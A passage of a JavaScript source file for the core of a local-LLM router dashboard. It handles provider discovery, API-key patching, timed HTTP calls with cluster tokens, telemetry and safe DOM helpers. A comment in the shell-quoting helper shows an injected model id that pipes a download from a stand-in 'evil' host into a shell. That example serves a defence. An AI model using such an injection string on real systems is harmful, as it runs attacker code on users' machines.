/* llm-swarm-router web dashboard — core.
 *
 * Load order (see index.html): dashboard.js -> schema-form.js -> pages/*.js
 * -> bootstrap.js. This file owns global state, the HTTP layer, the shared
 * DOM primitives every page is built from, config patching/save, and the
 * page router. Page modules register themselves into PAGE_RENDERERS; they
 * never talk to fetch() directly and never hard-code a colour.
 */

// Degraded-mode fallback only. The live roster comes from
// GET /netllm/v1/local-providers (the local twin of /netllm/v1/cloud/providers,
// added in Phase 4); this list is what renders before that call returns or if
// the agent is unreachable. Pinned to netllm_core.local_providers by
// tests/conformance/kit_local.py, so drift fails CI rather than silently
// omitting a provider from the discovery checkboxes.
const PROVIDERS_BOOTSTRAP = [
  // netllm:generated:begin:local-provider-ids
  "omlx",
  "ollama",
  "lmstudio",
  "vllm",
  "freetoken",
  "strata",
  "basalt",
  // netllm:generated:end:local-provider-ids
];
let PROVIDERS = [...PROVIDERS_BOOTSTRAP];
/** Provider id -> display label, filled from the registry once fetched. */
let PROVIDER_LABELS = {};
/** Full rows from GET /netllm/v1/local-providers (api_key_env, etc.). */
let LOCAL_PROVIDER_REGISTRY = [];

async function loadLocalProviderRegistry() {
  try {
    // api(), not bare fetch(): bootstrap awaits this call, so without the
    // shared timeout a stalled /local-providers alone would block start-up.
    // asArray/asObject keep a wrong-typed roster from poisoning the globals
    // every page reads (rows.map would otherwise throw *after* assignment).
    const rows = asArray(asObject(await api("/netllm/v1/local-providers")).providers)
      .map((r) => asObject(r))
      .filter((r) => typeof r.id === "string" && r.id);
    if (!rows.length) return;
    LOCAL_PROVIDER_REGISTRY = rows;
    PROVIDERS = rows.map((r) => r.id);
    PROVIDER_LABELS = Object.fromEntries(
      rows.map((r) => [r.id, r.short_label || r.display_name || r.id])
    );
  } catch (err) {
    // Keep the bootstrap roster; the discovery tab still works offline.
    console.warn("local-provider registry unavailable, using bootstrap", err);
  }
}

function normalizeDiscoveryUrl(url) {
  let raw = String(url || "").trim().replace(/\/+$/, "");
  if (!raw) return "";
  if (raw.endsWith("/v1")) return raw;
  try {
    const parsed = new URL(raw);
    if (parsed.protocol === "http:" || parsed.protocol === "https:") {
      return `${raw}/v1`;
    }
  } catch {
    /* keep raw */
  }
  return raw;
}

function enumerateDiscoveryServerUrls(discovery) {
  const rows = [];
  const seen = new Set();
  const providerUrls = asObject(discovery?.provider_urls);
  Object.entries(providerUrls).forEach(([provider, urls]) => {
    asArray(urls).forEach((url) => {
      const norm = normalizeDiscoveryUrl(url);
      if (norm && !seen.has(norm)) {
        seen.add(norm);
        rows.push({ url: norm, provider });
      }
    });
  });
  asArray(discovery?.custom_endpoints).forEach((url) => {
    const norm = normalizeDiscoveryUrl(url);
    if (norm && !seen.has(norm)) {
      seen.add(norm);
      rows.push({ url: norm, provider: "custom" });
    }
  });
  return rows;
}

function backendSummaryForDiscoveryUrl(url) {
  const norm = normalizeDiscoveryUrl(url);
  return asArray(state.configDraft?.routing?.backends).find(
    (b) => normalizeDiscoveryUrl(asObject(b).base_url) === norm
  );
}

/* ---------------- discovery.ignored_urls (the denylist) ----------------
 *
 * The web half of netllm_core.backend_credentials. Same normalisation
 * (normalizeDiscoveryUrl is normalize_backend_url), and the same precedence
 * rule: an entry that names a routing.backends URL is stored but INERT,
 * because an explicit backend override wins. Two pages need this — the
 * Backends page's "Ignore" action and the Network page's managed list — so
 * it lives in the core module rather than in either of them.
 */

/** Normalised ignore entries, as typed into the draft. */
function ignoredDiscoveryUrls() {
  return asArray(state.configDraft?.discovery?.ignored_urls)
    .map((u) => normalizeDiscoveryUrl(u))
    .filter(Boolean);
}

/** True when a routing.backends row (enabled or not) claims this URL. */
function ignoreOverruledByBackend(url) {
  const norm = normalizeDiscoveryUrl(url);
  if (!norm) return false;
  return asArray(state.configDraft?.routing?.backends).some(
    (b) => normalizeDiscoveryUrl(asObject(b).base_url) === norm
  );
}

/** True when discovery will actually skip this URL. */
function isDiscoveryUrlIgnored(url) {
  const norm = normalizeDiscoveryUrl(url);
  if (!norm) return false;
  return ignoredDiscoveryUrls().includes(norm) && !ignoreOverruledByBackend(norm);
}

/** Add to the draft's ignore list. Returns false when it was already there. */
function ignoreDiscoveryUrl(url) {
  const norm = normalizeDiscoveryUrl(url);
  if (!norm) return false;
  const draft = state.configDraft?.discovery;
  if (!draft) return false;
  const current = ignoredDiscoveryUrls();
  if (current.includes(norm)) return false;
  // Store the normalised form, so the list on screen is the list that is
  // compared. Never touches routing.backends or provider_urls: ignoring an
  // endpoint must stay undoable by deleting exactly one row.
  draft.ignored_urls = [...current, norm];
  markDirty();
  return true;
}

/** Remove every entry matching `url`. Returns false when none matched. */
function unignoreDiscoveryUrl(url) {
  const norm = normalizeDiscoveryUrl(url);
  const draft = state.configDraft?.discovery;
  if (!norm || !draft) return false;
  const next = ignoredDiscoveryUrls().filter((u) => u !== norm);
  if (next.length === ignoredDiscoveryUrls().length) return false;
  draft.ignored_urls = next;
  markDirty();
  return true;
}

function ensureDiscoveryCredentialsDraft() {
  if (!state.configDraft.discovery._serverCredentials) {
    state.configDraft.discovery._serverCredentials = {};
  }
  return state.configDraft.discovery._serverCredentials;
}

function renderDiscoveryCredentialsSection(root) {
  const rows = enumerateDiscoveryServerUrls(state.configDraft.discovery);
  root.appendChild(textEl("div", "field-label", "Server API keys"));
  if (!rows.length) {
    root.appendChild(
      textEl(
        "p",
        "field-help",
        "Pin a provider URL or custom server above to set a per-endpoint API key."
      )
    );
    return;
  }
  root.appendChild(
    textEl(
      "p",
      "field-help",
      "Stored in routing.backends (one key per URL). Global env vars still apply when no per-URL key is set."
    )
  );
  const creds = ensureDiscoveryCredentialsDraft();
  const card = el("div", "stack");
  rows.forEach(({ url, provider }) => {
    if (!creds[url]) creds[url] = { provider };
    const summary = backendSummaryForDiscoveryUrl(url);
    const group = el("div", "field");
    group.appendChild(
      textEl("label", "field-label", `${PROVIDER_LABELS[provider] || provider} — ${url}`)
    );
    const input = document.createElement("input");
    input.type = "password";
    input.autocomplete = "off";
    input.placeholder = summary?.api_key_set
      ? "•••••••• (unchanged if left blank)"
      : "API key (optional)";
    input.oninput = () => {
      creds[url]._pending_api_key = input.value;
      markDirty();
    };
    group.appendChild(input);
    const spec = LOCAL_PROVIDER_REGISTRY.find((r) => r.id === provider);
    if (spec?.api_key_env) {
      group.appendChild(
        textEl("p", "field-help", `Global fallback: ${spec.api_key_env}`)
      );
    }
    card.appendChild(group);
  });
  root.appendChild(card);
}

/*
 * Attach per-URL discovery keys the user typed on the Network page to the
 * routing.backends patch.
 *
 * This used to rebuild the whole list from a Map keyed by
 * normalizeDiscoveryUrl(base_url) — which appends "/v1" — and did so on *any*
 * save, whether or not a key had been typed. Two legitimate rows that differ
 * only by a trailing "/v1" (e.g. "http://host:9099" and "http://host:9099/v1")
 * normalise to the same key, so one row and its stored api_key were silently
 * deleted by a save the user believed to be unrelated. Since routing.backends
 * is sent as a full replacement, a dropped row is a dropped row on disk.
 *
 * So: touch nothing unless a credential is actually pending, mutate matched
 * rows in place (order preserved, new rows appended), and refuse outright to
 * emit a shorter list than we were handed.
 */
function applyDiscoveryCredentialPatch(routingPatch, draftRoot) {
  const draft = draftRoot || state.configDraft;
  const creds = asObject(draft?.discovery?._serverCredentials);
  const pending = enumerateDiscoveryServerUrls(draft?.discovery)
    .map((row) => ({ ...row, key: asObject(creds[row.url])._pending_api_key }))
    .filter((row) => row.key);
  if (!pending.length) return; // nothing typed — leave the patch exactly as built

  const original = asArray(routingPatch.backends);
  const rows = original.map((b) => ({ ...asObject(b) }));
  const claimed = new Set();
  const added = [];
  pending.forEach(({ url, provider, key }) => {
    // First unclaimed row wins, so two rows normalising to the same URL still
    // both survive — only one of them takes the key.
    const idx = rows.findIndex(
      (b) => !claimed.has(b) && normalizeDiscoveryUrl(b.base_url) === url
    );
    if (idx >= 0) {
      rows[idx].api_key = key;
      claimed.add(rows[idx]);
      return;
    }
    added.push({ base_url: url, provider, enabled: true, local: true, api_key: key });
  });

  const next = [...rows, ...added];
  // Belt and braces: attaching keys must never be able to lose a backend.
  if (next.length < original.length) return;
  routingPatch.backends = next;
}

// STRATEGIES was hand-maintained here; routing.default_strategy's options
// now come from the schema's Literal introspection (phase 3) instead.
const ROLES = ["peer", "gateway"];
// Fallback only, used when the admin config API is unreachable (offline
// dashboard) and configDraft.cloud.providers is empty. Once connected,
// the provider list comes from the agent's config summary (server is the
// single source of truth for the provider set + all display metadata —
// see admin.cloud_provider_registry_payload / GET /netllm/v1/cloud/providers).
const CLOUD_PROVIDER_IDS_BOOTSTRAP = [
  // netllm:generated:begin:cloud-provider-ids
  "moonshot",
  "zai",
  "openai",
  "anthropic",
  "openrouter",
  "dashscope",
  // netllm:generated:end:cloud-provider-ids
];

/** Page key -> nav label, in sidebar order. The router validates against this. */
const PAGES = [
  "overview",
  "backends",
  "models",
  "peers",
  "network",
  "routing",
  "cloud",
  "preferences",
  "integrations",
  "logs",
  "doctor",
];

const state = {
  page: "overview",
  // False until the first refresh() settles (either way). The router paints a
  // "still contacting the agent…" placeholder while it is false, so the shell
  // is usable immediately instead of waiting on the network — see render().
  firstLoadComplete: false,
  dirty: false,
  config: null,
  configDraft: null,
  // Form shape for the editable config sections — see
  // config_schema.py / GET /netllm/v1/config/schema. null until fetched
  // (or against an older agent that predates the endpoint); sections not
  // yet migrated to renderSchemaForm don't need it at all.
  configSchema: null,
  status: null,
  versionInfo: null,
  updateInfo: null,
  models: [],
  doctor: null,
  envText: "",
  envVars: {},
  lanPeers: [],
  healthy: false,
  pollTimer: null,
  telemetryPollTimer: null,
  telemetry: null,
  updatePollTimer: null,
  logsPollTimer: null,
  logs: null,
  adminWarned: false,
  // Set by api() on any 401/403; decides between the token bar and a banner.
  accessDenied: false,
  clusterToken: "",
  // Config fetched but not yet live. It replaces config/configDraft only in
  // the same step as a repaint — see adoptIncomingConfig().
  incomingConfig: null,
  /** True when GET /config differs from last-saved baseline while draft is dirty. */
  configDrift: false,
  lastUpdatedAt: null,
  // Models page filter/collapse (docs/models-ux-plan.md phase D).
  modelsSearchText: "",
  modelsCollapsedGroups: new Set(),
  // Pool detail drill-in (design 3a); null when the list is showing.
  openPoolId: null,
  // Logs page filters (design 2c).
  logLevelFilter: new Set(),
  logNodeFilter: "all",
  logSearchText: "",
  // Integrations page selection (design 3c).
  integrationClient: "cursor",
  integrationLocation: "same-machine",
  // Cloud page per-provider fetched catalogs, keyed by provider id —
  // AgentAPI.cloudProviderModels twin (GET /netllm/v1/cloud/providers/{id}/models).
  cloudCatalogs: {},
  cloudCatalogFetching: new Set(),
  // Cloud page credential verification (UI-7a), keyed by provider id.
  // `cloudVerifyResults` holds only the *just-ran* check, for immediate
  // feedback; the durable answer is `config.cloud.providers[id].verification`
  // on the config summary, because the agent — not this page — is what has to
  // remember it across a reload.
  cloudVerifyResults: {},
  cloudVerifying: new Set(),
  // Known-harness registry + live PATH detection, GET /netllm/v1/harnesses
  // (docs/cli-source-routing-plan.md Phase 4c/4d). null on an older agent
  // that predates the endpoint (404) -- the Integrations page section simply
  // doesn't render, same graceful-degrade pattern as configSchema.
  harnessRegistry: null,
};

/** Page key -> render function, populated by pages/*.js at load time. */
const PAGE_RENDERERS = {};

/** Register a page module. Called from each pages/*.js. */
function registerPage(key, renderer) {
  PAGE_RENDERERS[key] = renderer;
}

/* ---------------- feedback primitives ---------------- */

function showToast(msg) {
  const toast = document.getElementById("toast");
  toast.textContent = msg;
  toast.classList.add("show");
  setTimeout(() => toast.classList.remove("show"), 2400);
}

function setBanner(text, kind = "info") {
  const el = document.getElementById("global-banner");
  if (!text) {
    el.hidden = true;
    el.textContent = "";
    el.removeAttribute("data-kind");
    return;
  }
  el.hidden = false;
  el.setAttribute("data-kind", kind);
  el.textContent = text;
}

function markDirty(dirty = true) {
  state.dirty = dirty;
  document.getElementById("btn-save").disabled = !dirty;
  if (!dirty) {
    state.configDrift = false;
    updateConfigDriftBanner();
  }
}

/** Compare two config snapshots from GET /netllm/v1/config (stable JSON). */
function configSnapshotsEqual(a, b) {
  if (!a || !b) return a === b;
  return JSON.stringify(a) === JSON.stringify(b);
}

function updateConfigDriftBanner() {
  if (state.configDrift && state.dirty) {
    setBanner(
      "The running agent's configuration changed outside this dashboard (manual edit or restart). " +
        "Save would overwrite those changes with your unsaved edits. Refresh discards local edits and reloads from the agent.",
      "warn"
    );
    return;
  }
  if (!state.dirty && state.configDrift) {
    state.configDrift = false;
  }
}

/**
 * Make a fetched config live, unless there are unsaved edits to protect.
 *
 * Every control closes over the draft object it was rendered from, so swapping
 * `state.configDraft` without repainting leaves the controls on screen writing
 * into an orphan: the choice looks accepted and is never saved. Repaints can
 * be held back while a dropdown is open, so the swap has to wait with them.
 * paintPage() is therefore the caller, immediately before it rebuilds the DOM.
 */
function adoptIncomingConfig() {
  const config = state.incomingConfig;
  if (!config) return;
  state.incomingConfig = null;
  if (!state.dirty) {
    state.config = config;
    state.configDraft = cloneConfig(config);
    state.configDrift = false;
    updateConfigDriftBanner();
  } else if (state.config && !configSnapshotsEqual(config, state.config)) {
    state.configDrift = true;
    updateConfigDriftBanner();
  }
}

/** Pull the live agent config into config + configDraft (caller clears dirty). */
async function reloadConfigDraftFromAgent() {
  const config = await api("/netllm/v1/config");
  state.config = config;
  state.configDraft = cloneConfig(config);
  state.configDrift = false;
  updateConfigDriftBanner();
}

function cloneConfig(cfg) {
  return JSON.parse(JSON.stringify(cfg));
}

/* ---------------- shape guards ---------------- */

/*
 * Every value the dashboard renders arrives over HTTP from an agent that may
 * be a LAN peer, a proxy, or an older/newer build. `x?.y || []` defends
 * against a *missing* field but not against a present one of the wrong type:
 * `{"backends": "nope"}` still reaches `.map` and throws, which the router
 * turns into "This page failed to render". These two coerce instead, so a
 * wrong-typed payload degrades to an empty section.
 *
 * Read them as "the array/object this field is supposed to be, or nothing".
 */
function asArray(value) {
  return Array.isArray(value) ? value : [];
}

function asObject(value) {
  return value && typeof value === "object" && !Array.isArray(value) ? value : {};
}

/* ---------------- HTTP ---------------- */

/*
 * A hung endpoint is worse than a failing one: a request that is accepted and
 * never answered leaves `await fetch()` pending forever, so the first paint —
 * which used to wait on refresh() — never happened and the content area stayed
 * a blank rectangle with no banner and no way out but a reload. Every request
 * therefore carries an AbortController deadline.
 *
 * Per-call override via `options.timeoutMs`: the deep status probe
 * (?probe=1&probe_peers=1&scan=1) legitimately talks to every backend and peer
 * on the LAN, so it gets a wider budget instead of everything else getting a
 * slower one.
 */
const API_TIMEOUT_MS = 15000;
const API_DEEP_TIMEOUT_MS = 60000;

/*
 * The swarm cluster token, for a browser that is not on the agent's own
 * machine (a headless Linux or Windows node has no other GUI). Admin routes
 * accept "local client or Bearer cluster token"; without a way to send the
 * token this dashboard was permanently read-only from anywhere else.
 *
 * sessionStorage, not localStorage: the token is a mesh credential, so it
 * lasts for the tab and is gone when the tab closes.
 */
const CLUSTER_TOKEN_KEY = "netllm.clusterToken";

function storedClusterToken() {
  try {
    return window.sessionStorage.getItem(CLUSTER_TOKEN_KEY) || "";
  } catch {
    return "";
  }
}

function storeClusterToken(token) {
  try {
    if (token) window.sessionStorage.setItem(CLUSTER_TOKEN_KEY, token);
    else window.sessionStorage.removeItem(CLUSTER_TOKEN_KEY);
  } catch {
    /* storage blocked: the token then only lasts for this page load */
  }
  state.clusterToken = token || "";
}

async function api(path, options = {}) {
  const { timeoutMs = API_TIMEOUT_MS, ...init } = options;
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  const token = state.clusterToken || storedClusterToken();
  if (token) {
    init.headers = { ...(init.headers || {}), Authorization: `Bearer ${token}` };
  }
  try {
    // The signal covers the body read too, not just the headers: a response
    // whose stream never completes hangs res.json() exactly as hard.
    const res = await fetch(path, { ...init, signal: controller.signal });
    if (res.status === 401 || res.status === 403) {
      state.accessDenied = true;
    }
    if (!res.ok) {
      const text = await res.text();
      let message = text || `${res.status} ${res.statusText}`;
      try {
        const json = JSON.parse(text);
        if (json && typeof json.detail === "string") {
          message = json.detail;
        }
      } catch {
        /* keep raw text */
      }
      throw new Error(message);
    }
    if (res.status === 204) return null;
    const ct = res.headers.get("content-type") || "";
    // `return await`, deliberately: without it the finally below clears the
    // deadline before the body has been read, and a response whose stream
    // never completes would hang res.json() exactly as hard as the headers.
    if (ct.includes("application/json")) return await res.json();
    return await res.text();
  } catch (err) {
    // Name the path: these messages reach the banner and a bare
    // "The operation was aborted" tells the user nothing actionable.
    if (controller.signal.aborted) {
      throw new Error(`Request timed out after ${Math.round(timeoutMs / 1000)}s: ${path}`);
    }
    throw err;
  } finally {
    clearTimeout(timer);
  }
}

async function loadHealth() {
  try {
    await api("/health");
    state.healthy = true;
  } catch {
    state.healthy = false;
  }
}

function omlxAdminURLFromStatus(status) {
  if (status?.omlx_admin_url) return status.omlx_admin_url;
  // status.backends is republished peer data: it may be a string, or an array
  // with null entries, on a hostile or older agent.
  const omlx = asArray(status?.backends)
    .map((b) => asObject(b))
    .find(
      (b) =>
        b.provider === "omlx" &&
        b.enabled !== false &&
        asObject(b.health).status !== "offline"
    );
  if (!omlx?.base_url) return "http://127.0.0.1:8080/admin";
  let base = String(omlx.base_url).replace(/\/$/, "");
  if (base.endsWith("/v1")) base = base.slice(0, -3);
  return `${base}/admin`;
}

function updateOmlxAdminLink() {
  const btn = document.getElementById("btn-omlx-admin");
  if (!btn) return;
  // Built from status.omlx_admin_url or a backend base_url — both free text
  // from the config/status surface, so the scheme is not ours to trust. An
  // unsafe value leaves the button inert rather than href="javascript:…".
  setSafeHref(btn, omlxAdminURLFromStatus(state.status));
}

async function loadTelemetry(watch = true) {
  const q = watch ? "?watch=1" : "?watch=0";
  state.telemetry = await api(`/netllm/v1/telemetry${q}`);
}

/** Pages that show windowed traffic metrics and need telemetry polling. */
const METRICS_PAGES = ["overview", "peers", "backends", "models", "cloud"];

const METRICS_POLL_MS = 5000;

function pageUsesMetrics(page) {
  return METRICS_PAGES.includes(page);
}

/** Pick a server-declared span width, defaulting to five minutes. */
function telemetryWindowSpan(preferredSpan = 300) {
  const windows = asObject(state.telemetry?.router?.windows);
  const spans = asArray(windows.spans_s)
    .map(Number)
    .filter((n) => Number.isFinite(n) && n > 0);
  if (!spans.length) return null;
  return spans.includes(preferredSpan) ? preferredSpan : spans[0];
}

/** Normalize a ``by_backend`` / ``by_model`` row (nested or legacy flat). */
function telemetryTrafficRow(raw) {
  const row = asObject(raw);
  if (row.requests != null) return row;
  const requests = {};
  Object.entries(row).forEach(([key, value]) => {
    if (/^\d+$/.test(key)) requests[key] = Number(value) || 0;
  });
  return {
    requests,
    prompt_tokens: {},
    completion_tokens: {},
    avg_prefill_tps: {},
    avg_generation_tps: {},
  };
}

/**
 * Windowed request counts for a ledger dimension (`by_backend`, `by_model`).
 * Returns null when the agent predates the ledger.
 */
function telemetryWindowCounts(dimension, preferredSpan = 300) {
  const windows = asObject(state.telemetry?.router?.windows);
  const spans = asArray(windows.spans_s)
    .map(Number)
    .filter((n) => Number.isFinite(n) && n > 0);
  if (!spans.length) return null;
  const span = spans.includes(preferredSpan) ? preferredSpan : spans[0];
  const byId = new Map();
  let total = 0;
  Object.entries(asObject(windows[dimension])).forEach(([id, raw]) => {
    const row = telemetryTrafficRow(raw);
    const n = Number(asObject(row.requests)[String(span)]);
    if (!Number.isFinite(n) || n <= 0) return;
    byId.set(id, n);
    total += n;
  });
  return { byId, total, span };
}

/** One dimension key's windowed traffic row, or null when absent. */
function telemetryWindowRow(dimension, key, preferredSpan = 300) {
  const span = telemetryWindowSpan(preferredSpan);
  if (!span) return null;
  const raw = asObject(asObject(state.telemetry?.router?.windows)[dimension])[key];
  if (!raw) return null;
  const row = telemetryTrafficRow(raw);
  const spanKey = String(span);
  return {
    span,
    requests: Number(row.requests[spanKey]) || 0,
    promptTokens: Number(asObject(row.prompt_tokens)[spanKey]) || 0,
    completionTokens: Number(asObject(row.completion_tokens)[spanKey]) || 0,
    avgPrefillTps: asObject(row.avg_prefill_tps)[spanKey] ?? null,
    avgGenerationTps: asObject(row.avg_generation_tps)[spanKey] ?? null,
  };
}

/** Per-backend rolling latency from ``router.backends``. */
function telemetryBackendLatency(backendId) {
  const row = asArray(state.telemetry?.router?.backends)
    .map((b) => asObject(b))
    .find((b) => b.id === backendId);
  if (!row) return null;
  return {
    p50Ms: row.p50_ms ?? null,
    p95Ms: row.p95_ms ?? null,
    samples: Number(row.samples) || 0,
    windowS: row.window_s ?? null,
  };
}

/** Share of windowed routed requests for one backend id. */
function telemetryRoutedShare(backendId, preferredSpan = 300) {
  const counts = telemetryWindowCounts("by_backend", preferredSpan);
  if (!counts || !counts.total) return null;
  return (counts.byId.get(backendId) || 0) / counts.total;
}

/** "5 min" / "24 h" / "60 s" for a span the server declared. */
function telemetrySpanLabel(span) {
  if (span >= 86400) return `${Math.round(span / 86400)} d`;
  if (span >= 3600) return `${Math.round(span / 3600)} h`;
  if (span >= 60) return `${Math.round(span / 60)} min`;
  return `${span} s`;
}

/** Nullable tok/s for display — distinct from zero. */
function telemetryRateText(value) {
  return value == null ? "—" : formatTps(value);
}

/* ---------------- DOM primitives ---------------- */

function el(tag, cls) {
  const node = document.createElement(tag);
  if (cls) node.className = cls;
  return node;
}

/* Bidi overrides and C0/C1 controls. A model id or hostname carrying U+202E
 * renders its suffix reversed, so "…dine.exe" can display as "…exe.nid" —
 * a display spoof that survives correct escaping. Stripped on the way in;
 * they carry no meaning in any value this dashboard shows. */
const UNSAFE_TEXT_CHARS =
  /[\u0000-\u0008\u000b-\u001f\u007f-\u009f\u200e\u200f\u202a-\u202e\u2066-\u2069]/g;

function sanitizeText(value) {
  return String(value).replace(UNSAFE_TEXT_CHARS, "");
}

function textEl(tag, cls, content) {
  const node = el(tag, cls);
  // textContent, never innerHTML: model ids, hostnames and log lines are
  // attacker-influenced strings that reach almost every page.
  node.textContent = content == null ? "" : sanitizeText(content);
  return node;
}

/**
 * POSIX single-quoted shell word.
 *
 * Model ids come from backends, and a backend may be a peer on the LAN
 * (swarm.py republishes peer-supplied health.models through /v1/models). Any
 * snippet the user is invited to copy and run must therefore treat every
 * interpolated value as hostile: an id like `x'; curl evil|sh; echo '`
 * otherwise becomes three commands on their clipboard.
 */
function shellQuote(value) {
  return `'${String(value).replace(/'/g, "'\\''")}'`;
}

/**
 * Quoted string literal for a config snippet (TOML basic string / YAML or
 * JSON double-quoted scalar). JSON.stringify escapes quotes, backslashes and
 * newlines, which is exactly the overlap of those three grammars — without
 * it a model id containing `"` plus a newline writes arbitrary extra keys
 * into the file the user is told to paste.
 */
function configQuote(value) {
  return JSON.stringify(String(value == null ? "" : value));
}

/**
 * A URL safe to put in href/src. Only http(s) survives; anything else —
 * `javascript:`, `data:`, `vbscript:` — returns "". Update payloads and
 * backend metadata reach these attributes, and `target=_blank` is a
 * mitigation, not a guarantee.
 */
function safeHref(url) {
  const raw = String(url == null ? "" : url).trim();
  if (!raw) return "";
  try {
    const parsed = new URL(raw, window.location.href);
    return parsed.protocol === "http:" || parsed.protocol === "https:"
      ? parsed.href
      : "";
  } catch {
    return "";
  }
}

/** Set `href` only when the URL is safe; otherwise render as inert text. */
function setSafeHref(anchor, url) {
  const safe = safeHref(url);
  if (safe) {
    anchor.href = safe;
    return true;
  }
  anchor.removeAttribute("href");
  anchor.setAttribute("aria-disabled", "true");
  return false;
}

function codeEl(content) {
  return textEl("code", "", content);
}

/**
 * The brand mark, correct in both themes.
 *
 * This used to be a <picture> with `media="(prefers-color-scheme: dark)"`
 * switching between logo-light.png and logo-dark.png. A picture's media query
 * can only ever see the *OS* preference, so pinning a theme in Preferences
 * (which sets `data-theme` on the root) left the black mark on a dark
 * background. The two files are the same monochrome glyph inverted, so one
 * asset plus a CSS inversion is both correct and half the bytes — see
 * `.brand-logo img` in dashboard.css, layered like dashboard-tokens.css:
 * OS preference first, explicit override wins.
 */
function brandLogoEl(size) {
  const wrap = el("span", "brand-logo");
  const img = el("img");
  img.src = "logo-light.png";
  img.alt = "";
  img.width = size;
  img.height = size;
  wrap.appendChild(img);
  return wrap;
}

/** Standard page heading. `aside` may be a string or a node. */
function pageHeader(root, title, subtitle, aside) {
  const head = el("div", "page-header");
  const left = el("div");
  left.appendChild(textEl("h1", "", title));
  if (subtitle) left.appendChild(textEl("div", "page-sub", subtitle));
  head.appendChild(left);
  if (aside) {
    const right = el("div", "page-header-aside");
    right.append(typeof aside === "string" ? textEl("span", "", aside) : aside);
    head.appendChild(right);
  }
  root.appendChild(head);
  return head;
}

/** A titled panel. Returns the body element to append into. */
function panel(root, title, note, modifier) {
  const card = el("div", modifier ? `panel ${modifier}` : "panel");
  if (title || note) {
    const head = el("div", "panel-head");
    // A real heading, not a styled div: the page h1 is the only heading on the
    // page otherwise, so screen-reader users get no outline to navigate the
    // 44 panels by. `.panel-title` still carries all the styling.
    if (title) head.appendChild(textEl("h2", "panel-title", title));
    if (note) {
      head.appendChild(
        typeof note === "string" ? textEl("div", "panel-note", note) : note
      );
    }
    card.appendChild(head);
  }
  const body = el("div", "panel-body");
  card.appendChild(body);
  root.appendChild(card);
  return body;
}

/* ---------------- collapsible sections ----------------
 *
 * One implementation for every accordion on every page, so a section that
 * folds behaves identically wherever it lives.
 *
 * Native <details>/<summary>, never a div with aria-expanded: the browser
 * gives keyboard operation, the correct screen-reader role and state, and —
 * the one no hand-rolled version reproduces — find-in-page expands a closed
 * section when the match is inside it. A collapsed section that Ctrl-F cannot
 * reach is a section the user cannot find.
 *
 * Three rules the component enforces so pages cannot get them individually
 * wrong:
 *
 *   1. Open/closed persists. render() rebuilds the whole page on every 5s
 *      poll, so without storage a section you opened would shut again a few
 *      seconds later, mid-edit.
 *   2. `forceOpen` wins over both the stored state and the default. A section
 *      holding an unsaved edit, a validation error or a failing status must
 *      never be the thing hiding it. Callers compute the condition; the
 *      component guarantees it is honoured.
 *   3. A closed section still says something. `summary` is the count/status
 *      line rendered while closed, so the section can be skipped without
 *      being opened.
 */

const SECTION_STORAGE_KEY = "netllm.sections";

/** `{sectionKey: bool}` from localStorage; `{}` when unavailable or corrupt. */
function storedSectionStates() {
  try {
    const parsed = JSON.parse(window.localStorage.getItem(SECTION_STORAGE_KEY) || "{}");
    return parsed && typeof parsed === "object" && !Array.isArray(parsed) ? parsed : {};
  } catch {
    // Private mode, a quota error, or a hand-edited value. Defaults apply.
    return {};
  }
}

function storedSectionOpen(key, fallback) {
  if (!key) return fallback;
  const value = storedSectionStates()[key];
  return typeof value === "boolean" ? value : fallback;
}

function setStoredSectionOpen(key, open) {
  if (!key) return;
  try {
    const all = storedSectionStates();
    all[key] = !!open;
    window.localStorage.setItem(SECTION_STORAGE_KEY, JSON.stringify(all));
  } catch {
    /* private mode — the section still works, it just forgets */
  }
}

/**
 * A collapsible titled section. Returns the body element to append into,
 * exactly like `panel()`.
 *
 * options:
 *   storageKey  string   persistence key under `netllm.sections`. Omit for a
 *                        section whose state should not be remembered.
 *   defaultOpen boolean  state on first visit (default false).
 *   forceOpen   boolean  open regardless of stored/default state.
 *   forceReason string   why it was force-opened, shown in the header.
 *   summary     string|Node  rendered in the header, visible only while closed.
 *   modifier    string   accent class on the box (accent-ok/warn/danger).
 *   boxClass    string   "panel" (default) or "inset" for a card inside a panel.
 */
function collapsiblePanel(root, title, note, options) {
  const opts = asObject(options);
  const boxClass = opts.boxClass || "panel";
  const classes = [boxClass, "collapsible", opts.modifier].filter(Boolean);
  const box = el("details", classes.join(" "));

  // forceOpen deliberately does not write to storage: it is a temporary
  // condition (an unsaved edit, a failing probe), and letting it overwrite the
  // user's choice would leave the section open forever once the edit is saved.
  const forced = !!opts.forceOpen;
  const open = forced || storedSectionOpen(opts.storageKey, !!opts.defaultOpen);
  box.open = open;

  const head = el("summary", "panel-head collapsible-head");
  // One heading element is the only non-phrasing content <summary> accepts, so
  // the note and the closed-state summary live inside it. That also puts them
  // in the summary's accessible name, which is what a screen-reader user hears
  // before deciding whether to expand.
  const heading = el("h2", "panel-title collapsible-title");
  heading.appendChild(el("span", "disclosure"));
  heading.appendChild(textEl("span", "collapsible-label", title || ""));
  if (note) {
    heading.appendChild(
      typeof note === "string" ? textEl("span", "panel-note", note) : note
    );
  }
  heading.appendChild(el("span", "spacer"));
  if (forced && opts.forceReason) {
    heading.appendChild(textEl("span", "collapsible-forced", opts.forceReason));
  }
  if (opts.summary != null && opts.summary !== "") {
    const meta =
      typeof opts.summary === "string"
        ? textEl("span", "collapsible-meta", opts.summary)
        : opts.summary;
    if (meta.classList) meta.classList.add("collapsible-meta");
    heading.appendChild(meta);
  }
  head.appendChild(heading);
  box.appendChild(head);

  const body = el("div", "panel-body");
  box.appendChild(body);
  root.appendChild(box);

  // `toggle` also fires for the `box.open` assignment above (it is queued as a
  // task, so it lands after this function returns). Tracking the last value we
  // are responsible for means that initial event is a no-op and only a real
  // user toggle is persisted.
  let last = open;
  box.addEventListener("toggle", () => {
    if (box.open === last) return;
    last = box.open;
    setStoredSectionOpen(opts.storageKey, box.open);
  });
  return body;
}

/**
 * True when `path` (dotted, e.g. "routing.backends") differs between the
 * staged draft and the saved config — the "this section holds an unsaved
 * edit" test every `forceOpen` on a config section is built from.
 */
function draftDiffers(path) {
  if (!state.config || !state.configDraft) return false;
  try {
    return (
      JSON.stringify(getByPath(state.configDraft, path) ?? null) !==
      JSON.stringify(getByPath(state.config, path) ?? null)
    );
  } catch {
    // A draft holding a cycle (it should not) must not take the page down.
    return false;
  }
}

function statusDot(kind) {
  return el("span", `status-dot ${kind || ""}`.trim());
}

function pill(kind, text) {
  const node = el("span", `pill ${kind}`);
  node.appendChild(el("span", "dot"));
  node.appendChild(document.createTextNode(text));
  return node;
}

function statBlock(label, value, unit, modifier) {
